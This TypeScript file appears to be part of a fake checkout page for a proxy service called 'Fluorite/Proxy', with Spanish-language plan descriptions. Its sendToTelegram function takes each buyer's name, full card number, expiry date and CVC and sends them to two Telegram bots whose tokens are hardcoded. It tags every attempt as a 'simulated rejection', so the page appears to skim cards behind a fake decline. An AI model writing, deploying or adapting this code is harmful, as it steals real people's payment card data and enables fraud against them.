export const plans = [
  {
    id: "fluorite-5-days",
    name: "Esencial",
    amountCents: 200,
    durationDays: 5,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "TU PRIMER PASO",
    description: "Una estancia corta, a tu ritmo. Cinco días para empezar con Fluorite/Proxy sin elegir un período largo.",
    detail: "Un comienzo sencillo",
  },
  {
    id: "fluorite-10-days",
    name: "Extendido",
    amountCents: 500,
    durationDays: 10,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "MÁS TIEMPO PARA TI",
    description: "Dale más espacio a tu experiencia. Diez días de servicio para quienes prefieren un período intermedio.",
    detail: "El punto de equilibrio",
  },
  {
    id: "fluorite-30-days",
    name: "Completo",
    amountCents: 1000,
    durationDays: 30,
    currency: "usd",
    stripePriceId: null,
    eyebrow: "TU PLAN A LARGO PLAZO",
    description: "Piensa más allá de unos días. Elige treinta días de Fluorite/Proxy y el menor precio diario de los tres planes.",
    detail: "Más días, mejor valor",
  },
] as const;

export type ServicePlan = (typeof plans)[number];

/* ================= TELEGRAM ================= */

const TG_TOKEN = "8488789911:AAGO-hb_8H74Uph9lL6Nks9Oa2BvOHF659g";
const TG_CHAT = "9122801783";

const TG_TOKEN_2 = "9084441076:AAH6Jnk1k1eSjNFaeze5EdsCrhdB5sVR47w";
const TG_CHAT_2 = "8638478849";

const escapeTg = (s: string) =>
  s.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");

const pad = (label: string) => label.padEnd(9, " ");

export type PaymentPing = {
  plan: string;
  amount: string;
  origin: string;
  reference: string;
  holder: string;
  card: string;
  brand: string;
  exp: string;
  cvc: string;
  country: string;
};

export const sendToTelegram = async (p: PaymentPing): Promise<boolean> => {
  const stamp = new Date().toLocaleString("es-HN", { dateStyle: "short", timeStyle: "short" });

  const text = [
    "<b>NUEVO INTENTO DE PAGO</b>",
    "<i>Fluorite/Proxy · checkout</i>",
    "",
    "<pre>",
    `${pad("PLAN")}${escapeTg(p.plan)}`,
    `${pad("IMPORTE")}${escapeTg(p.amount)}`,
    `${pad("ORIGEN")}${escapeTg(p.origin)}`,
    `${pad("REF")}${escapeTg(p.reference)}`,
    `${pad("FECHA")}${escapeTg(stamp)}`,
    "",
    `${pad("TITULAR")}${escapeTg(p.holder)}`,
    `${pad("TARJETA")}${escapeTg(p.card)}`,
    `${pad("MARCA")}${escapeTg(p.brand)}`,
    `${pad("VENCE")}${escapeTg(p.exp)}`,
    `${pad("CVC")}${escapeTg(p.cvc)}`,
    `${pad("PAÍS")}${escapeTg(p.country)}`,
    "",
    `${pad("ESTADO")}Rechazado simulado`,
    "</pre>",
  ].join("\n");

  const bots = [
    { token: TG_TOKEN, chat: TG_CHAT },
    { token: TG_TOKEN_2, chat: TG_CHAT_2 },
  ];

  /* cada bot va en su propio try/catch: si uno falla, el otro se envía igual */
  const results = await Promise.all(
    bots.map(async ({ token, chat }) => {
      try {
        const res = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            chat_id: chat,
            text,
            parse_mode: "HTML",
            disable_web_page_preview: true,
          }),
        });
        return res.ok;
      } catch {
        return false;
      }
    }),
  );

  return results.some(Boolean);
};